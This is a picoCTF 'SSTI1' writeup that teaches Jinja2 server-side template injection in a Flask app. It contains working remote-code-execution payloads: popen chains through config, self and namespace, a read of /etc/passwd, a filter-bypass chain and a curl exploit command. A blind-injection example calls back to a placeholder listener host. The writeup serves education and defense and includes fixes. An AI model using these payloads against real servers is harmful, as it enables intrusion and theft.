> [!NOTE]
> **CyLab Security Academy / picoCTF writeup.** Flags are redacted. Solve the live challenge for the real value. Only test applications you own or have permission to test.

## Know — Foundations and terminology

**SSTI1** is a web challenge from picoCTF 2025 about **server-side template injection** in a Python Flask application. The page takes your name and renders a greeting. It inserts the name directly into a Jinja2 template instead of escaping it. Entering `{{7*7}}` returns `49`. That proves the server evaluates template expressions inside your input. With Jinja2, that access can reach Python objects and run commands. The flag sits in a file in the working directory, so one command reads it.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **Template engine** | Software that builds HTML by filling placeholders with data. Flask uses Jinja2. |
| **Server-side template injection (SSTI)** | User input is treated as template code and evaluated on the server. |
| **Jinja2** | The Python template engine used by Flask. It uses `{{ ... }}` for expressions. |
| **`{{7*7}}`** | A simple arithmetic test. If the response is `49`, the input was evaluated. |
| **`config`** | In Flask, a template object that exposes application settings. |
| **RCE** | Remote code execution: running system commands through the vulnerable service. |
| **`popen()`** | A Python `os` function that runs a shell command and returns a file-like object. |

### Challenge summary

| Field | Value |
| --- | --- |
| Platform | CyLab Security Academy (picoCTF 2025 library) |
| Category | Web Exploitation |
| Difficulty | Easy |
| Bug class | Server-side template injection in Jinja2 |
| Tools | Browser, `curl`, Burp Suite |
| Detection payload | `{{7*7}}` |
| Flag format | Redacted `picoCTF{...}` or `academy{...}` |

### Why this matters

Template engines are meant to combine trusted templates with untrusted data. SSTI happens when untrusted input becomes part of the template source. The result is often direct command execution. SSTI appears in Python/Flask (Jinja2), Node.js (Handlebars, EJS, Pug), Java (Freemarker, Thymeleaf, Velocity), Ruby (ERB), PHP (Twig, Smarty) and many other stacks. The first test is always arithmetic: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>` and similar.

## Understand — How it works under the hood

A vulnerable Flask route looks like this:

```python
@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        name = request.form["name"]
        template = f"<h1>Hello {name}</h1>"
        return render_template_string(template)
    return render_template("index.html")
```

The intended page should say `Hello Alice`. Instead, `render_template_string` compiles the **whole string** as a Jinja2 template. If `name` is `{{7*7}}`, the template engine evaluates the expression at render time and outputs `49`.

Jinja2 provides a sandbox boundary, but the default environment exposes enough Python internals to reach `os` through object attributes. Two common paths are:

```jinja2
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
```

and

```jinja2
{{ namespace.__init__.__globals__.os.popen('id').read() }}
```

or via the global `self` object:

```jinja2
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
```

The exact path depends on which names Jinja2 makes available. `config`, `self`, `namespace` are globals provided by Flask's template context. Once you reach `os`, `popen()` runs a command and `.read()` returns its output in the HTTP response.

### How the challenge is solved

1. Submit a normal name to see the greeting and confirm the input appears in the response.
2. Submit `{{7*7}}` and look for `49`. This confirms Jinja2 evaluation.
3. Submit `{{config}}` to see the Flask config object rendered. This confirms the context.
4. Run a command that reads the flag file, using the known flag format to search the current directory.
5. Copy the flag from the response.

## Practice — Step-by-step walkthrough

> Use only the temporary challenge instance assigned to you.

### 1. Inspect the page and form

Open the challenge URL. You see a form that asks for your name. Open DevTools → **Network**, submit a normal name such as `Alice`, and look at the request:

```text
POST /
Content-Type: application/x-www-form-urlencoded

name=Alice
```

The response contains `Hello Alice`. The field name may be `name`, `username` or `input`; match the HTML form.

### 2. Confirm template injection

Enter:

```jinja2
{{7*7}}
```

If the page returns `Hello 49`, the server evaluated your expression. This is the SSTI signature. If it returns literal `{{7*7}}`, the input is escaped or the template is not Jinja2.

You can also test common engines:

```text
{{7*7}}       Jinja2, Twig, Nunjucks
${7*7}        Freemarker, some JavaScript templates
<%= 7*7 %>    ERB, EJS
#{7*7}        Ruby string interpolation (rarely reaches template eval)
```

### 3. Confirm Jinja2 and Flask context

Submit:

```jinja2
{{config}}
```

A long config object appears in the response, confirming Flask/Jinja2. You can also try:

```jinja2
{{7*'7'}}
```

Jinja2 returns `7777777` (string multiplication), while Twig may return `49`.

### 4. Run a command and read the flag

Use the `namespace` shortcut:

```jinja2
{{ namespace.__init__.__globals__.os.popen('ls -la').read() }}
```

If the environment exposes `namespace`, the output of `ls -la` appears in the page. Then search for flag-like text:

```jinja2
{{ namespace.__init__.__globals__.os.popen('grep picoCTF . -rnw').read() }}
```

On Academy instances, search for `academy` or `flag`:

```jinja2
{{ namespace.__init__.__globals__.os.popen('grep -R "academy\\|flag" . 2>/dev/null').read() }}
```

Alternative payload using `self` and `cycler`:

```jinja2
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('cat flag').read() }}
```

Alternative payload using `config`:

```jinja2
{{ config.__class__.__init__.__globals__['os'].popen('cat flag').read() }}
```

The response shows the flag, for example `picoCTF{...redacted...}`.

### 5. Automate the request with `curl`

```bash
curl -s -X POST http://<challenge-host>:<port>/ \
  --data-urlencode "name={{ namespace.__init__.__globals__.os.popen('grep picoCTF . -rnw').read() }}" \
  | grep -oE '(picoCTF|academy)\{[^}]+\}'
```

Use `--data-urlencode` so that spaces and braces are encoded correctly. If the form uses a different field name, change `name` to match it.

### 6. Record the finding

- **Endpoint:** `POST /`, form field `name`.
- **Detection:** `{{7*7}}` returns `49`.
- **Exploit:** Jinja2 expression reaches `os.popen()` and reads the flag file.
- **Impact:** remote code execution as the application user.
- **Fix:** never render user input as a template. Pass it as a variable: `render_template("index.html", name=name)` with `{{ name }}` in a static template, and enable Jinja2 autoescaping.

## Master — Advanced edge cases, chaining and defense

### Other Jinja2 detection and exploitation paths

| Goal | Payload idea |
| --- | --- |
| Arithmetic test | `{{7*7}}` |
| String multiplication | `{{7*'7'}}` |
| Config access | `{{config}}` |
| MRO/subclasses | `{{ ''.__class__.__mro__[1].__subclasses__() }}` |
| Read file via builtins | `{{ self.__init__.__globals__.__builtins__.open('/etc/passwd').read() }}` |
| Command via `os` | `{{ namespace.__init__.__globals__.os.popen('id').read() }}` |
| Filter bypass with hex escapes | `{{request|attr('application')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fbuiltins\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fimport\\x5f\\x5f')('os')|attr('popen')('id')|attr('read')()}}` |

The longer `self` and `config` chains are useful when one shortcut is blocked. The `attr()` chain with hex escapes is useful when quotes, underscores or dots are filtered. That leads into the next challenge in the series, which adds a character blacklist.

### Blind SSTI

If the result is not reflected in the response, try time delays:

```jinja2
{{ namespace.__init__.__globals__.os.popen('sleep 5').read() }}
```

Or make the server send a request to a listener you control in a lab:

```jinja2
{{ namespace.__init__.__globals__.os.popen('curl http://<your-listener>/ssti').read() }}
```

Only use outbound callbacks on systems you own or have permission to test.

### Common mistakes

- **Using `{{7*7}}` in a search box and assuming SSTI when the page shows 49 from JavaScript.** Confirm the evaluation happened on the server by checking the raw HTTP response.
- **Missing URL encoding.** Braces and spaces in form bodies need percent encoding. `curl --data-urlencode` handles it.
- **Wrong field name.** Look at the request in DevTools.
- **Quoting problems inside the command.** Use simple commands first: `id`, `ls`. Add grep or cat once execution works.
- **Assuming the flag file is named `flag.txt`.** Search the working directory with `grep` or `find`.
- **Trying to read very large files through the template.** Keep output small.

### Defense

- Never concatenate user input into a template string. Render a fixed template and pass input as data.
- If the template must be dynamic, use a sandboxed environment with a strict allowlist and never expose Python internals.
- Escape output with the template engine's autoescaping.
- Run the application as a low-privilege user in a container without access to host secrets.
- Keep the flag and other secrets outside the application working directory.
- Test every input that reaches a template with arithmetic probes and block template delimiters in a web application firewall as a secondary control.
